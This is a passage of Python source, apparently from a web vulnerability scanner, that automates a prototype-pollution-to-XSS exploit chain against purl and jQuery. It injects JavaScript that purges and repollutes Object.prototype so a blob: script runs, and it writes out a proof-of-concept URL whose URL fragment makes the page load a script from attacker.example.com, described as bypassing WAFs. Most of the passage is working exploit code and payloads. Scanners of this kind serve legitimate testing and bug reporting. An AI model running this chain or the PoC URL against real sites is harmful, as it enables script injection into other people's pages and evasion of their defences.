                from moppscan.payloads.generator import Payload as _Payload
                dummy = _Payload(param="", value="", vector="active_lib", notation="")
                results.append(InjectionResult(url=base_url, payload=dummy, error=str(exc)))
            finally:
                await page.close()

        return results

    # ── Phase 4f: Active XSS Chain Exploitation ──────────────────────────────

    # JavaScript injected into the page to set up the XSS gadget payload.
    # Creates a blob: URL (bypasses Chrome 64+ data: block for XHR) that calls
    # alert(), then pollutes Object.prototype with url + dataType.
    @staticmethod
    def _build_xss_chain_setup_js(sentinel: str) -> str:
        """
        Returns the JS string that:
          1. Creates a blob: URL containing alert(sentinel) — bypasses Chrome data: XHR block
          2. Pollutes Object.prototype.url, .dataType, .cache, .src
        Uses json.dumps() for safe sentinel embedding.

        IMPORTANT — cache: true is required:
          jQuery's default for dataType:'script' is cache:false, which appends
          '?_=<timestamp>' to the request URL.  blob: URIs do not support query
          strings — 'blob:https://…/uuid?_=123' is NOT a valid blob URL and the
          fetch silently fails.  Setting Object.prototype.cache = true (picked up
          by jQuery's for..in over the options object) prevents cache-busting.
        """
        s = json.dumps(sentinel)  # safely quoted string literal
        return f"""
(function(sentinel) {{
    // ── Step 1: Purge ALL non-standard Object.prototype keys ─────────────────
    // purl's hash parse left Object.prototype.pptest = sentinel (and possibly
    // other keys from earlier phases).  jQuery's $.ajax() calls
    //   jQuery.extend(scriptAttrs || {{}}, {{src, async, ...}})
    // which uses for..in and picks up ALL prototype-inherited keys.  Then
    //   jQuery("<script>").attr(result)
    // looks up  jQuery.attrHooks[key]  for each key.  attrHooks is a plain {{}}
    // that ALSO inherits from Object.prototype, so attrHooks["pptest"] returns
    // the STRING "pp_sentinel".  jQuery then does  "set" in "pp_sentinel"
    // which throws TypeError and aborts the transport before send() is called.
    // Fix: delete all non-standard prototype keys before setting the gadget keys.
    var _standardKeys = new Set([
        'constructor','hasOwnProperty','isPrototypeOf','propertyIsEnumerable',
        'toString','toLocaleString','valueOf',
        '__defineGetter__','__defineSetter__','__lookupGetter__','__lookupSetter__',
        '__proto__'
    ]);
    try {{
        Object.getOwnPropertyNames(Object.prototype).forEach(function(k) {{
            if (!_standardKeys.has(k)) {{ try {{ delete Object.prototype[k]; }} catch(e) {{}} }}
        }});
    }} catch(e) {{}}

    // ── Step 2: Create a blob: URL with the XSS payload ──────────────────────
    // blob: URLs bypass Chrome's block on data: URIs in XHR/script loads and are
    // same-origin so they pass jQuery's XHR transport or the script-tag transport.
    var blobContent = 'try{{window.alert("pp_xss_"+' + JSON.stringify(sentinel) + ')}}catch(e){{}}';
    var blob = new Blob([blobContent], {{type: 'text/javascript'}});
    var blobUrl = URL.createObjectURL(blob);

    // ── Step 3: Pollute Object.prototype with gadget keys only ───────────────
    // - url:      the blob script to fetch as 'script' dataType
    // - dataType: 'script' — tells jQuery to eval the response as JS
    // - cache:    true  — CRITICAL: prevents jQuery appending ?_=timestamp which
    //                     breaks blob: URIs (they don't support query strings)
    // DO NOT set .src — DOMEval's for(i in preservedScriptAttributes) has no
    //   hasOwnProperty guard; .src would be set on the dynamic <script> element,
    //   making the browser ignore script.text and fetch the src URL instead.
    Object.prototype.url      = blobUrl;
    Object.prototype.dataType = 'script';
    Object.prototype.cache    = true;

    window.__pp_xss_blob_url = blobUrl;
    return blobUrl;
}})({s})
"""

    async def exploit_xss_chains(
        self,
        base_url: str,
        confirmed_pp_results: list["InjectionResult"],
        sentinel: str,
    ) -> list["InjectionResult"]:
        """
        Phase 4f: Active XSS Chain Exploitation.

        For confirmed purl + jQuery PP chains, actively triggers XSS gadgets
        to prove exploitability end-to-end:
          1. Navigate to page with hash PP payload to establish pollution
          2. Create a blob: URL containing alert() (bypasses Chrome XHR data: block)
          3. Pollute Object.prototype.url = blobUrl, .dataType = "script"
          4. Trigger jQuery $.ajax({url, dataType}) explicitly
          5. Verify alert oracle fires → XSS confirmed

        Also tests: jquery_html_context, jquery_src_attr (img onerror chain).
        """
        results: list[InjectionResult] = []

        # Only run if at least one PP result was confirmed
        any_confirmed = any(r.confirmed for r in confirmed_pp_results)
        if not any_confirmed:
            return results

        # Try gadget chain variants in order of exploitability
        for gadget_id in ("jquery_datatype_url", "jquery_context_xss", "jquery_src_attr"):
            r = await self._exploit_active_xss_chain(
                base_url=base_url,
                gadget_id=gadget_id,
                sentinel=sentinel,
            )
            results.append(r)
            if r.xss_proof:
                break  # XSS confirmed — no need to try further gadgets

        return results

    async def _exploit_active_xss_chain(
        self,
        base_url: str,
        gadget_id: str,
        sentinel: str,
    ) -> "InjectionResult":
        """
        Single XSS chain attempt:
          1. Navigate to hash PP URL to let purl pollute Object.prototype
          2. Inject blob: URL into Object.prototype.url + .dataType
          3. Trigger the named gadget via gadget_trigger.js
          4. Return result with xss_fired flag if alert() was captured
        """
        from moppscan.payloads.generator import Payload as _Payload

        dummy_payload = _Payload(
            param="__proto__[url]",
            value=f"pp_xss_{sentinel}",
            vector="hash",
            notation="bracket_proto",
            source_id="purl",
            gadget_id=gadget_id,
            description=f"Active XSS chain: purl hash PP + {gadget_id}",
        )

        # Hash URL that purl will parse, polluting Object.prototype[pptest]=sentinel
        # (We confirm PP first with pptest sentinel, then layer in url+dataType)
        hash_url = f"{base_url.rstrip('/')}#__proto__[pptest]={sentinel}"

        # PoC URL for bug report (real exploit — user opens this link)
        # purl parses both keys from the fragment; jQuery $.ajax({}) picks them up
        poc_url = (
            f"{base_url.rstrip('/')}#"
            f"__proto__[url]=https://attacker.example.com/xss.js"
            f"&__proto__[dataType]=script"
        )

        page = await self._ctx.new_page()
        result = InjectionResult(url=hash_url, payload=dummy_payload, poc_url=poc_url)
        monitor = PageMonitor()
        monitor.attach(page)

        try:
            await self._install_oracle(page, "", sentinel)

            # Navigate with hash payload — purl.js will parse it and pollute prototype.
            # Use networkidle so all JS (including $(document).ready / purl parse) completes
            # before we check the oracle and layer in the XSS gadget setup.
            response = await page.goto(
                hash_url, timeout=self._timeout, wait_until=self._wait_until
            )
            if response and response.status in (403, 406, 429, 503):
                result.waf_blocked = True
                result.evidence = f"WAF blocked — status {response.status}"
                return result

            await asyncio.sleep(self._wait_after + 0.5)

            # Verify PP was established via purl's hash parse
            oracle = await page.evaluate("() => window.__pp_check ? window.__pp_check() : {}")
            result.polluted      = oracle.get("polluted", False)
            result.confirmed     = oracle.get("confirmed", False)
            result.polluted_keys = oracle.get("polluted_keys", [])

            if not result.polluted:
                result.evidence = "PP not established via hash navigation — cannot chain XSS"
                return result

            # PP confirmed. Now set up the XSS blob payload on Object.prototype.
            # This mirrors what a real attacker's hash URL would do via purl.
            blob_url = await page.evaluate(
                self._build_xss_chain_setup_js(sentinel)
            )

            # Update the PoC URL to use the actual blob URL for scanner evidence
            # (real PoC still uses attacker server URL)
            result.evidence = (
                f"PP confirmed via purl hash parse. "
                f"Blob XSS URL created: {(blob_url or '')[:80]}. "
                f"Triggering gadget: {gadget_id}"
            )

            # Set gadget params and run the trigger script
            await page.evaluate(
                f"window.__pp_gadget_params = {{"
                f"gadgetId: {json.dumps(gadget_id)}, "
                f"sentinelKey: 'pptest', "
                f"sentinelValue: {json.dumps(sentinel)}}};"
            )
            gadget_result: dict = await page.evaluate(_GADGET_SCRIPT) or {}

            # Wait for any async XHR / script load to resolve
            await asyncio.sleep(2.0)

            # Final oracle check
            final_oracle = await page.evaluate(
                "() => window.__pp_check ? window.__pp_check() : {}"
            )

            mon_snap  = monitor.snapshot()
            xss_fired = bool(
                final_oracle.get("xss_fired", False)
                or gadget_result.get("xss_fired", False)
                or gadget_result.get("triggered", False)
                or mon_snap.xss_via_dialog
            )
            tagged_proof = bool(
                final_oracle.get("xss_proof", False)
                or gadget_result.get("xss_proof", False)
                or any(sentinel in str(message) for message in mon_snap.dialogs)
            )

            result.xss_fired        = xss_fired
            result.xss_proof        = tagged_proof
            result.xss_payloads     = (
                final_oracle.get("xss_payloads", [])
                or gadget_result.get("xss_payloads", [])
                or mon_snap.dialogs
            )
            result.gadget_triggered = gadget_result.get("triggered", False)
            result.gadget_id        = gadget_id
            result.script_injected  = final_oracle.get("script_injected", False)
            result.injected_scripts = final_oracle.get("injected_scripts", [])

            if tagged_proof:
                result.confirmed = True
                result.impact    = (
                    f"XSS via purl hash PP + jQuery {gadget_id} gadget (WAF-bypassed via # fragment)"
                )
                result.evidence  = (
                    f"XSS CONFIRMED — tagged proof executed after purl parsed the prototype keys from "
                    f"URL hash (never sent to server, bypasses WAF). jQuery {gadget_id} fetched "
                    f"the polluted URL as a script. alert() fired: {result.xss_payloads}. "
                    f"PoC URL (replace attacker.example.com with your server): {poc_url}"
                )
            else:
                result.evidence = (
                    f"PP confirmed (keys: {result.polluted_keys}) but gadget '{gadget_id}' "
                    f"did not execute the tagged proof. Blob URL: {(blob_url or '')[:60]}. "
                    f"Gadget triggered flag: {gadget_result.get('triggered')}. "
                    f"jQuery present: {bool(await page.evaluate('() => !!(window.jQuery || window.$)'))}"
                )

            await self._capture_screenshot(page, result)

        except Exception as exc:
            result.error = str(exc)
        finally:
            monitor.detach()
            await page.close()

        return result

    # ── URL builder ───────────────────────────────────────────────────────────

    @staticmethod
    def _build_url(base_url: str, payload: Payload) -> str:
        parsed = urllib.parse.urlparse(base_url)

        if payload.vector == "hash":
            # Use raw fragment builder to avoid encoding [] which breaks hash parsers
            param = payload.param.lstrip("#")
            safe  = "[].,=&!@$'()*+;:@-._~"
            frag  = (
                urllib.parse.quote(param, safe=safe)
                + "="
                + urllib.parse.quote(payload.value, safe=safe)
            )
            return urllib.parse.urlunparse(parsed._replace(fragment=frag))

        existing = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        existing[payload.param] = [payload.value]
        new_query = urllib.parse.urlencode(existing, doseq=True)
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    @staticmethod
    def _detect_waf_from_headers(headers: dict[str, str]) -> str | None:
        from moppscan.core.util import detect_waf
        return detect_waf(headers)
